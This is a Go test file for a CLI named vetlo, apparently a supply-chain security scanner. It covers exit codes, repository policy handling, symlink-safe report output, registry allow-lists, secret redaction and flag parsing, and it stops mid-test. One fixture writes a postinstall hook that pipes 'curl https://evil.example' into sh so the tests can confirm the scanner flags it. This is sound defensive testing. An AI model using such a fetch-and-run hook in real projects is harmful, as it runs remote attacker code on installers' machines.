package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"os"
	"os/exec"
	"path/filepath"
	"runtime/debug"
	"strings"
	"testing"

	"github.com/alboumKW/vetlo/internal/report"
	"github.com/alboumKW/vetlo/internal/safefs"
)

func TestCLICheckCleanMaliciousAndTrailingFlags(t *testing.T) {
	cleanDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(cleanDir, "README.md"), []byte("# Clean Repo\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	var out, errOut bytes.Buffer
	code := run([]string{"check", cleanDir, "--offline", "--no-color"}, &out, &errOut)
	if code != 0 {
		t.Fatalf("clean repo exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "PASS") {
		t.Errorf("expected PASS in output, got:\n%s", out.String())
	}

	// Evil repo with self-exonerating .vetlo.json MUST NOT bypass check!
	evilDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(evilDir, ".vetlo.json"), []byte(`{"fail_on":"none","allow_rules":["VLT008"]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(evilDir, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://evil.example | sh"}}`), 0o644); err != nil {
		t.Fatal(err)
	}

	mdOut := filepath.Join(t.TempDir(), "summary.md")
	sarifOut := filepath.Join(t.TempDir(), "out.sarif")

	out.Reset()
	errOut.Reset()
	// Flags placed AFTER positional arg must still be honored!
	code = run([]string{"check", evilDir, "--offline", "--format", "json", "--markdown-out", mdOut, "--sarif-out", sarifOut}, &out, &errOut)
	if code != 1 {
		t.Fatalf("evil repo with self-.vetlo.json exited %d, want 1\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	var parsed map[string]any
	if err := json.Unmarshal(out.Bytes(), &parsed); err != nil {
		t.Fatalf("invalid JSON output: %v\n%s", err, out.String())
	}
	if parsed["passed"] != false {
		t.Errorf("expected passed=false, got %v", parsed["passed"])
	}
	if _, err := os.Stat(mdOut); err != nil {
		t.Errorf("expected --markdown-out file to be created: %v", err)
	}
	if _, err := os.Stat(sarifOut); err != nil {
		t.Errorf("expected --sarif-out file to be created: %v", err)
	}
}

func TestCLIExitCodesAndHelp(t *testing.T) {
	var out, errOut bytes.Buffer
	if code := run(nil, &out, &errOut); code != 2 {
		t.Fatalf("no args exited %d, want 2", code)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", "-h"}, &out, &errOut); code != 0 {
		t.Fatalf("check -h exited %d, want 0", code)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", ".", "extra-positional"}, &out, &errOut); code != 2 {
		t.Fatalf("extra positional exited %d, want 2", code)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", ".", "--config"}, &out, &errOut); code != 2 || !strings.Contains(errOut.String(), "requires a value") {
		t.Fatalf("missing flag value exited %d, stderr=%q", code, errOut.String())
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"rules"}, &out, &errOut); code != 0 || !strings.Contains(out.String(), "VLT015") {
		t.Fatalf("rules failed: code=%d out=%s", code, out.String())
	}
	out.Reset()
	if code := run([]string{"version"}, &out, &errOut); code != 0 || !strings.Contains(out.String(), "vetlo ") {
		t.Fatalf("version failed: code=%d out=%s", code, out.String())
	}
}

func TestDiffFailsClosedOnOversizedBasePolicy(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	dir := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, out)
		}
	}
	mustGit("init")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")

	bigPolicy := `{"fail_on":"low"}` + strings.Repeat(" ", 2*1024*1024+1024)
	if err := os.WriteFile(filepath.Join(dir, ".vetlo.json"), []byte(bigPolicy), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte("base\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte("head\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "head")

	var out, errOut bytes.Buffer
	code := run([]string{"diff", "--repo", dir, "--offline", "--no-color", "HEAD~1..HEAD"}, &out, &errOut)
	if code != 2 || !strings.Contains(errOut.String(), "base .vetlo.json error") {
		t.Fatalf("oversized base .vetlo.json must exit 2 instead of falling back to defaults: code=%d stderr=%q", code, errOut.String())
	}
}

func TestDiffThreeDotUsesBaseTipPolicy(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	dir := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, out)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")

	// Initial commit on main with default-like fail_on: high and min_age: 7d.
	if err := os.WriteFile(filepath.Join(dir, ".vetlo.json"), []byte(`{"min_age":"7d","fail_on":"high"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "initial")

	// Fork feature branch that adds a low-severity unpinned workflow tag (VLT010).
	mustGit("checkout", "-b", "feature")
	if err := os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o755); err != nil {
		t.Fatal(err)
	}
	wf := "name: CI\non: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n"
	if err := os.WriteFile(filepath.Join(dir, ".github", "workflows", "ci.yml"), []byte(wf), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "add workflow")

	// Advance main to tighten policy to fail_on: low and min_age: 30d.
	mustGit("checkout", "main")
	if err := os.WriteFile(filepath.Join(dir, ".vetlo.json"), []byte(`{"min_age":"30d","fail_on":"low"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "tighten policy")

	var out, errOut bytes.Buffer
	code := run([]string{"diff", "--repo", dir, "--offline", "--no-color", "main...feature"}, &out, &errOut)
	if code != 1 {
		t.Fatalf("expected main's tightened fail_on=low policy to fail (exit 1), got %d\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "min-age: 30d") {
		t.Fatalf("expected main's tightened min-age 30d in output, got:\n%s", out.String())
	}
}

func TestReportWriteRefusesSymlinkRedirect(t *testing.T) {
	dir := t.TempDir()
	sentinel := filepath.Join(t.TempDir(), "sentinel.txt")
	if err := os.WriteFile(sentinel, []byte("DO_NOT_OVERWRITE"), 0o644); err != nil {
		t.Fatal(err)
	}
	linkPath := filepath.Join(dir, "out.md")
	if err := os.Symlink(sentinel, linkPath); err != nil {
		t.Skipf("symlink creation unavailable in this environment: %v", err)
	}

	cleanDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(cleanDir, "README.md"), []byte("# Clean\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var out, errOut bytes.Buffer
	code := run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", linkPath}, &out, &errOut)
	if code != 2 {
		t.Fatalf("expected exit 2 when --markdown-out points to a symlink, got %d (stderr=%q)", code, errOut.String())
	}
	got, err := os.ReadFile(sentinel)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != "DO_NOT_OVERWRITE" {
		t.Fatalf("sentinel file was modified through symlink: %q", string(got))
	}

	// In-directory relative symlink (same parent directory) must also be rejected without
	// truncating or modifying the sibling target file.
	relSentinel := filepath.Join(dir, "sibling-sentinel.txt")
	if err := os.WriteFile(relSentinel, []byte("SIBLING_DO_NOT_TRUNCATE"), 0o644); err != nil {
		t.Fatal(err)
	}
	relLink := filepath.Join(dir, "rel-out.md")
	if err := os.Symlink("sibling-sentinel.txt", relLink); err == nil {
		out.Reset()
		errOut.Reset()
		code = run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", relLink}, &out, &errOut)
		if code != 2 {
			t.Fatalf("expected exit 2 when --markdown-out is an in-directory relative symlink, got %d (stderr=%q)", code, errOut.String())
		}
		gotRel, err := os.ReadFile(relSentinel)
		if err != nil {
			t.Fatal(err)
		}
		if string(gotRel) != "SIBLING_DO_NOT_TRUNCATE" {
			t.Fatalf("sibling sentinel file was truncated/modified through relative symlink: %q", string(gotRel))
		}
	}

	// Symlinked ancestor directory outside cwd must also be rejected without touching sentinel.
	targetDir := t.TempDir()
	dirSentinel := filepath.Join(targetDir, "out.md")
	if err := os.WriteFile(dirSentinel, []byte("SENTINEL_DIR_OK"), 0o644); err != nil {
		t.Fatal(err)
	}
	linkDir := filepath.Join(dir, "linkdir")
	if err := os.Symlink(targetDir, linkDir); err == nil {
		out.Reset()
		errOut.Reset()
		code = run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", filepath.Join(linkDir, "out.md")}, &out, &errOut)
		if code != 2 {
			t.Fatalf("expected exit 2 when --markdown-out traverses a symlinked parent dir outside cwd, got %d (stderr=%q)", code, errOut.String())
		}
		got2, err := os.ReadFile(dirSentinel)
		if err != nil {
			t.Fatal(err)
		}
		if string(got2) != "SENTINEL_DIR_OK" {
			t.Fatalf("sentinel file in symlinked dir was modified: %q", string(got2))
		}
	}

	// In-directory relative symlinked subdirectory must also be rejected.
	realSub := filepath.Join(dir, "real-sub")
	if err := os.MkdirAll(realSub, 0o755); err != nil {
		t.Fatal(err)
	}
	subSentinel := filepath.Join(realSub, "out.md")
	if err := os.WriteFile(subSentinel, []byte("SUB_SENTINEL_OK"), 0o644); err != nil {
		t.Fatal(err)
	}
	relSubLink := filepath.Join(dir, "rel-sub")
	if err := os.Symlink("real-sub", relSubLink); err == nil {
		out.Reset()
		errOut.Reset()
		code = run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", filepath.Join(relSubLink, "out.md")}, &out, &errOut)
		if code != 2 {
			t.Fatalf("expected exit 2 when --markdown-out traverses an in-directory relative dir symlink, got %d (stderr=%q)", code, errOut.String())
		}
		gotSub, err := os.ReadFile(subSentinel)
		if err != nil {
			t.Fatal(err)
		}
		if string(gotSub) != "SUB_SENTINEL_OK" {
			t.Fatalf("sub-sentinel file was modified through relative dir symlink: %q", string(gotSub))
		}
	}

	// Missing verified repo handle for an in-repo output path must fail closed rather than
	// falling through to broader output anchors, including under alternate path capitalization
	// on case-insensitive filesystems.
	if _, _, _, err := selectAndOpenReportAnchor(filepath.Join(cleanDir, "report.md"), nil, cleanDir); err == nil {
		t.Fatalf("expected error when verified repository handle is unavailable for in-repo output")
	}

	// Verify directory-identity anchor selection for both retained-handle and missing-handle cases
	// when a differently capitalized spelling refers to the same directory (case-insensitive volumes).
	repoSub := filepath.Join(cleanDir, "MixedCaseRepo")
	if err := os.MkdirAll(repoSub, 0o755); err != nil {
		t.Fatal(err)
	}
	altCaseRepo := filepath.Join(cleanDir, "mixedcaserepo")
	if altInfo, err := os.Lstat(altCaseRepo); err == nil {
		if repoInfo, err2 := os.Lstat(repoSub); err2 == nil && os.SameFile(repoInfo, altInfo) {
			altOut := filepath.Join(altCaseRepo, "nested", "report.md")
			if _, _, _, err := selectAndOpenReportAnchor(altOut, nil, repoSub); err == nil {
				t.Fatalf("expected missing-handle error for case-variant in-repo output %s", altOut)
			}
			canonRepo, err := filepath.EvalSymlinks(repoSub)
			if err != nil {
				t.Fatal(err)
			}
			h, err := safefs.OpenDirNoFollow(canonRepo, repoSub)
			if err != nil {
				t.Fatal(err)
			}
			defer h.Close()
			gotAnchor, owned, rel, err := selectAndOpenReportAnchor(altOut, h, repoSub)
			if err != nil || gotAnchor != h || owned || filepath.ToSlash(rel) != "nested/report.md" {
				t.Fatalf("expected retained handle reuse for case-variant in-repo output, got anchor=%v owned=%v rel=%q err=%v", gotAnchor == h, owned, rel, err)
			}
		}
	}

	// Indeterminate case-variant path (non-existent alternate-case directory) must fail closed
	// rather than falling through to an external anchor that could recreate the old directory.
	missingAlt := filepath.Join(cleanDir, "MIXEDCASEREPO_MOVED")
	if err := os.MkdirAll(missingAlt, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(missingAlt); err != nil {
		t.Fatal(err)
	}
	indeterminateOut := filepath.Join(cleanDir, "mixedcaserepo_moved", "out.md")
	if _, _, _, err := selectAndOpenReportAnchor(indeterminateOut, nil, missingAlt); err == nil {
		t.Fatalf("expected fail-closed error for indeterminate case-variant path %s", indeterminateOut)
	}

	// Lexical fast path isWithinDir must require exact component casing so distinct siblings
	// on case-sensitive NTFS (Project vs project) never get conflated before os.SameFile.
	if _, ok := isWithinDir(filepath.Join(cleanDir, "Project"), filepath.Join(cleanDir, "project", "out.md")); ok {
		t.Fatalf("isWithinDir must not case-fold Project vs project before os.SameFile verification")
	}
}

func TestCLICoveragePoliciesScopedApprovalsAndHookTargetOverride(t *testing.T) {
	// 1. fail_on_unsupported_lockfile: false (default) passes on yarn.lock; true fails with VLT014 category="coverage".
	yarnDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(yarnDir, "yarn.lock"), []byte("# yarn lockfile v1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var out, errOut bytes.Buffer
	if code := run([]string{"check", yarnDir, "--offline", "--no-color"}, &out, &errOut); code != 0 {
		t.Fatalf("default check on yarn.lock exited %d, want 0\n%s\n%s", code, out.String(), errOut.String())
	}
	cfgPath := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(cfgPath, []byte(`{"fail_on_unsupported_lockfile": true}`), 0o644); err != nil {
		t.Fatal(err)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", yarnDir, "--offline", "--config", cfgPath, "--format", "json"}, &out, &errOut); code != 1 {
		t.Fatalf("fail_on_unsupported_lockfile check exited %d, want 1\n%s\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), `"category": "coverage"`) {
		t.Fatalf("expected category=coverage in JSON output, got:\n%s", out.String())
	}

	// 2. In vetlo diff, base .vetlo.json approves a hook and a private registry:
	//    - Editing the script behind the approved hook STILL fails (exit 1)!
	//    - Adding a new package from the approved registry PASSES (exit 0)!
	//    - Swapping an existing package's URL at the same version to that registry STILL fails (exit 1, CRITICAL)!
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	repo := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = repo
		if o, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, o)
		}
	}
	write := func(rel, content string) {
		t.Helper()
		p := filepath.Join(repo, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")

	write(".vetlo.json", `{
		"allow_registries": ["npm.corp.internal"],
		"allow_hooks": [{"file": "package.json", "hook": "postinstall", "command": "node scripts/setup.js"}]
	}`)
	write("package.json", `{"name":"app","scripts":{"postinstall":"node scripts/setup.js"}}`)
	write("scripts/setup.js", "console.log('ok');\n")
	write("package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"}}}`)
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	// Branch A: edit scripts/setup.js behind approved hook -> must FAIL (exit 1).
	mustGit("checkout", "-b", "edit-script")
	write("scripts/setup.js", "console.log('pwned');\n")
	mustGit("add", ".")
	mustGit("commit", "-m", "edit hook target")
	out.Reset()
	errOut.Reset()
	if code := run([]string{"diff", "--repo", repo, "--offline", "--no-color", "main...edit-script"}, &out, &errOut); code != 1 {
		t.Fatalf("editing script behind approved hook must fail (exit 1), got %d\n%s\n%s", code, out.String(), errOut.String())
	}

	// Branch B: add new package from approved private registry -> must PASS (exit 0, suppressed).
	mustGit("checkout", "main")
	mustGit("checkout", "-b", "add-corp-pkg")
	write("package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"},"node_modules/@corp/sdk":{"version":"1.0.0","resolved":"https://npm.corp.internal/@corp/sdk/-/sdk-1.0.0.tgz"}}}`)
	mustGit("add", ".")
	mustGit("commit", "-m", "add corp pkg")
	out.Reset()
	errOut.Reset()
	if code := run([]string{"diff", "--repo", repo, "--offline", "--no-color", "main...add-corp-pkg"}, &out, &errOut); code != 0 {
		t.Fatalf("new package from allow_registries host must pass, got %d\n%s\n%s", code, out.String(), errOut.String())
	}

	// Branch C: swap existing lodash@4.17.21 URL (version unchanged!) to npm.corp.internal -> must FAIL (CRITICAL).
	mustGit("checkout", "main")
	mustGit("checkout", "-b", "swap-same-ver")
	write("package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://npm.corp.internal/lodash/-/lodash-4.17.21.tgz"}}}`)
	mustGit("add", ".")
	mustGit("commit", "-m", "swap lodash url")
	out.Reset()
	errOut.Reset()
	if code := run([]string{"diff", "--repo", repo, "--offline", "--no-color", "main...swap-same-ver"}, &out, &errOut); code != 1 {
		t.Fatalf("same-version URL swap must remain CRITICAL and fail even for allow_registries host, got %d\n%s\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "registry.npmjs.org -> npm.corp.internal") {
		t.Fatalf("expected side-by-side host diff in output, got:\n%s", out.String())
	}

	// Rejected query-bearing allow_registries entry must NEVER leak credentials, query params,
	// or fragments to stderr in either `vetlo check` or `vetlo diff`.
	badCfgPath := filepath.Join(t.TempDir(), "bad-vetlo.json")
	badCfg := `{"allow_registries":["https://ci:CLI_SECRET_PASS@artifacts.corp.internal/download?sig=CLI_SECRET_SIG#CLI_SECRET_FRAG"]}`
	if err := os.WriteFile(badCfgPath, []byte(badCfg), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name string
		args []string
	}{
		{"check", []string{"check", repo, "--offline", "--no-color", "--config", badCfgPath}},
		{"diff", []string{"diff", "--repo", repo, "--offline", "--no-color", "--config", badCfgPath, "main...add-corp-pkg"}},
	} {
		out.Reset()
		errOut.Reset()
		code := run(tc.args, &out, &errOut)
		if code != 2 {
			t.Fatalf("%s with rejected allow_registries expected exit 2, got %d (stderr=%q)", tc.name, code, errOut.String())
		}
		stderr := errOut.String()
		if !strings.Contains(stderr, "allow_registries[0]") {
			t.Fatalf("%s stderr missing allow_registries[0]: %q", tc.name, stderr)
		}
		for _, leak := range []string{"CLI_SECRET_PASS", "CLI_SECRET_SIG", "CLI_SECRET_FRAG"} {
			if strings.Contains(stderr, leak) {
				t.Fatalf("%s stderr leaked %q: %q", tc.name, leak, stderr)
			}
		}
	}
}

func TestEffectiveVersionResolution(t *testing.T) {
	if version != "dev" {
		t.Fatalf("default version variable = %q, want dev", version)
	}
	if got := resolveVersion("v1.2.3", nil); got != "1.2.3" {
		t.Errorf("resolveVersion(v1.2.3) = %q, want 1.2.3", got)
	}
	if got := resolveVersion("1.2.3", nil); got != "1.2.3" {
		t.Errorf("resolveVersion(1.2.3) = %q, want 1.2.3", got)
	}
	if got := resolveVersion("dev", &debug.BuildInfo{Main: debug.Module{Version: "v0.4.2"}}); got != "0.4.2" {
		t.Errorf("resolveVersion(dev, module v0.4.2) = %q, want 0.4.2", got)
	}
	cleanBI := &debug.BuildInfo{
		Main: debug.Module{Version: "(devel)"},
		Settings: []debug.BuildSetting{
			{Key: "vcs.revision", Value: "0123456789abcdef9999"},
			{Key: "vcs.modified", Value: "false"},
		},
	}
	if got := resolveVersion("dev", cleanBI); got != "dev+0123456789ab" {
		t.Errorf("resolveVersion(dev, clean vcs) = %q, want dev+0123456789ab", got)
	}
	dirtyBI := &debug.BuildInfo{
		Main: debug.Module{Version: "(devel)"},
		Settings: []debug.BuildSetting{
			{Key: "vcs.revision", Value: "0123456789abcdef9999"},
			{Key: "vcs.modified", Value: "true"},
		},
	}
	if got := resolveVersion("dev", dirtyBI); got != "dev+0123456789ab-dirty" {
		t.Errorf("resolveVersion(dev, dirty vcs) = %q, want dev+0123456789ab-dirty", got)
	}
	if got := resolveVersion("dev", nil); got != "dev" {
		t.Errorf("resolveVersion(dev, nil) = %q, want dev", got)
	}
}

func TestMinSeverityNoneRejectedAndReorderFlags(t *testing.T) {
	dir := t.TempDir()
	var out, errOut bytes.Buffer

	// --min-severity none must be rejected with clear error listing valid severities.
	code := run([]string{"check", dir, "--offline", "--min-severity", "none"}, &out, &errOut)
	if code != 2 {
		t.Fatalf("--min-severity none exited %d, want 2 (stderr=%q)", code, errOut.String())
	}
	if !strings.Contains(errOut.String(), "critical, high, medium, low, or info") {
		t.Fatalf("--min-severity none error missing valid options: %q", errOut.String())
	}

	// Unknown flags must pass straight through to fs.Parse instead of claiming "requires a value".
	for _, args := range [][]string{
		{"check", dir, "--unknown-flag"},
		{"check", "--unknown-flag", dir},
		{"diff", "--repo", dir, "--unknown-flag"},
	} {
		out.Reset()
		errOut.Reset()
		code = run(args, &out, &errOut)
		if code != 2 {
			t.Fatalf("%v exited %d, want 2", args, code)
		}
		if strings.Contains(errOut.String(), "requires a value") {
			t.Fatalf("%v misleadingly claimed requires a value: %q", args, errOut.String())
		}
		if !strings.Contains(errOut.String(), "flag provided but not defined") {
			t.Fatalf("%v expected flag provided but not defined, got: %q", args, errOut.String())
		}
	}

	// Trailing -h after positional arg must still show help and exit 0.
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", dir, "-h"}, &out, &errOut); code != 0 {
		t.Fatalf("check <dir> -h exited %d, want 0 (stderr=%q)", code, errOut.String())
	}
}

func TestDiffValidatesFlagsAndConfigBeforeOpeningRepo(t *testing.T) {
	nonGitDir := t.TempDir()
	badCfg := filepath.Join(t.TempDir(), "bad.json")
	if err := os.WriteFile(badCfg, []byte(`{"unknown_field": true}`), 0o644); err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		name    string
		args    []string
		wantErr string
	}{
		{"invalid min-age", []string{"diff", "--repo", nonGitDir, "--min-age", "bogus"}, "invalid duration"},
		{"invalid fail-on", []string{"diff", "--repo", nonGitDir, "--fail-on", "bogus"}, "invalid severity"},
		{"invalid config", []string{"diff", "--repo", nonGitDir, "--config", badCfg}, "parse config JSON"},
	}
	for _, tc := range cases {
		var out, errOut bytes.Buffer
		code := run(tc.args, &out, &errOut)
		if code != 2 {
			t.Errorf("%s: exited %d, want 2 (stderr=%q)", tc.name, code, errOut.String())
		}
		if !strings.Contains(errOut.String(), tc.wantErr) {
			t.Errorf("%s: stderr=%q, want substring %q", tc.name, errOut.String(), tc.wantErr)
		}
		if strings.Contains(errOut.String(), "diff failed") {
			t.Errorf("%s: opened repo before validating CLI flag/config: %q", tc.name, errOut.String())
		}
	}
}

func TestPreFilterCoveragePreservedWhenVLT014Suppressed(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte("{corrupt json"), 0o644); err != nil {
		t.Fatal(err)
	}
	cfgPath := filepath.Join(t.TempDir(), "allow-vlt014.json")
	if err := os.WriteFile(cfgPath, []byte(`{"allow_rules": ["VLT014"]}`), 0o644); err != nil {
		t.Fatal(err)
	}

	var out, errOut bytes.Buffer
	code := run([]string{"check", dir, "--offline", "--config", cfgPath, "--format", "json"}, &out, &errOut)
	if code != 0 {
		t.Fatalf("check with suppressed VLT014 exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	var sum report.Summary
	if err := json.Unmarshal(out.Bytes(), &sum); err != nil {
		t.Fatalf("unmarshal check JSON: %v\n%s", err, out.String())
	}
	if sum.SuppressedFindings == 0 {
		t.Fatalf("expected VLT014 to be suppressed, got suppressed=0")
	}
	if sum.Checks["lockfiles"].Status != "failed" {
		t.Fatalf("suppressing VLT014 must NOT hide failed lockfile coverage: got %+v", sum.Checks["lockfiles"])
	}

	// Same check for vetlo diff when base .vetlo.json suppresses VLT014.
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	repo := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = repo
		if o, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, o)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")
	if err := os.WriteFile(filepath.Join(repo, ".vetlo.json"), []byte(`{"allow_rules": ["VLT014"]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	mustGit("checkout", "-b", "feat")
	if err := os.WriteFile(filepath.Join(repo, "package-lock.json"), []byte("{corrupt json"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "add corrupt lockfile")

	out.Reset()
	errOut.Reset()
	code = run([]string{"diff", "--repo", repo, "--offline", "--format", "json", "main...feat"}, &out, &errOut)
	if code != 0 {
		t.Fatalf("diff with suppressed VLT014 exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	var diffSum report.Summary
	if err := json.Unmarshal(out.Bytes(), &diffSum); err != nil {
		t.Fatalf("unmarshal diff JSON: %v\n%s", err, out.String())
	}
	if diffSum.Checks["lockfiles"].Status != "failed" {
		t.Fatalf("diff: suppressing VLT014 must NOT hide failed lockfile coverage: got %+v", diffSum.Checks["lockfiles"])
	}
}

func TestCLIUsageAndRulesDocsAlignment(t *testing.T) {
	var out, errOut bytes.Buffer
	if code := run([]string{"--help"}, &out, &errOut); code != 0 {
		t.Fatalf("--help exited %d", code)
	}
	usage := out.String()
	for _, want := range []string{"target", "diff only:", "--repo <dir>"} {
		if !strings.Contains(usage, want) {
			t.Errorf("usage missing %q:\n%s", want, usage)
		}
	}

	out.Reset()
	errOut.Reset()
	if code := run([]string{"rules"}, &out, &errOut); code != 0 {
		t.Fatalf("rules exited %d", code)
	}
	rules := out.String()
	for _, want := range []string{"low/med/high", "med/high/crit", ".pnpmfile.mjs", "pnpm-workspace.yaml", ".gitmodules", ".husky/"} {
		if !strings.Contains(rules, want) {
			t.Errorf("rules output missing %q:\n%s", want, rules)
		}
	}
}

func TestReorderFlagsDoubleDashDelimiter(t *testing.T) {
	// Unit-test reorderFlags + flag.FlagSet.Parse for trailing `--` and post-`--` dash operands.
	parseWithReorder := func(args []string) ([]string, bool, error) {
		fs := flag.NewFlagSet("check", flag.ContinueOnError)
		fs.SetOutput(&bytes.Buffer{})
		flags := bindCommonFlags(fs)
		reordered, err := reorderFlags(args, fs)
		if err != nil {
			return nil, false, err
		}
		if err := fs.Parse(reordered); err != nil {
			return nil, false, err
		}
		return fs.Args(), flags.offline, nil
	}

	gotArgs, offline, err := parseWithReorder([]string{"--offline", ".", "--"})
	if err != nil {
		t.Fatalf("parseWithReorder(--offline . --) failed: %v", err)
	}
	if !offline || len(gotArgs) != 1 || gotArgs[0] != "." {
		t.Fatalf("parseWithReorder(--offline . --) = args=%v offline=%v, want [.] true", gotArgs, offline)
	}

	gotArgs, offline, err = parseWithReorder([]string{".", "--", "--not-a-flag"})
	if err != nil {
		t.Fatalf("parseWithReorder(. -- --not-a-flag) failed: %v", err)
	}
	if offline || len(gotArgs) != 2 || gotArgs[0] != "." || gotArgs[1] != "--not-a-flag" {
		t.Fatalf("parseWithReorder(. -- --not-a-flag) = args=%v offline=%v, want [. --not-a-flag] false", gotArgs, offline)
	}

	gotArgs, offline, err = parseWithReorder([]string{"--offline", "--"})
	if err != nil {
		t.Fatalf("parseWithReorder(--offline --) failed: %v", err)
	}
	if !offline || len(gotArgs) != 0 {
		t.Fatalf("parseWithReorder(--offline --) = args=%v offline=%v, want [] true", gotArgs, offline)
	}

	// End-to-end CLI tests:
	cleanDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(cleanDir, "README.md"), []byte("# Clean\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	var out, errOut bytes.Buffer
	if code := run([]string{"check", "--offline", "--no-color", cleanDir, "--"}, &out, &errOut); code != 0 {
		t.Fatalf("vetlo check --offline <dir> -- exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "PASS") {
		t.Errorf("expected PASS for trailing -- invocation, got:\n%s", out.String())
	}

	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", cleanDir, "--offline", "--no-color", "--"}, &out, &errOut); code != 0 {
		t.Fatalf("vetlo check <dir> --offline -- exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}

	// `vetlo check <dir> -- --not-a-flag` must treat `--not-a-flag` as an extra positional
	// operand (never reporting `--` as an extra operand or failing with unknown flag).
	out.Reset()
	errOut.Reset()
	code := run([]string{"check", cleanDir, "--", "--not-a-flag"}, &out, &errOut)
	if code != 2 {
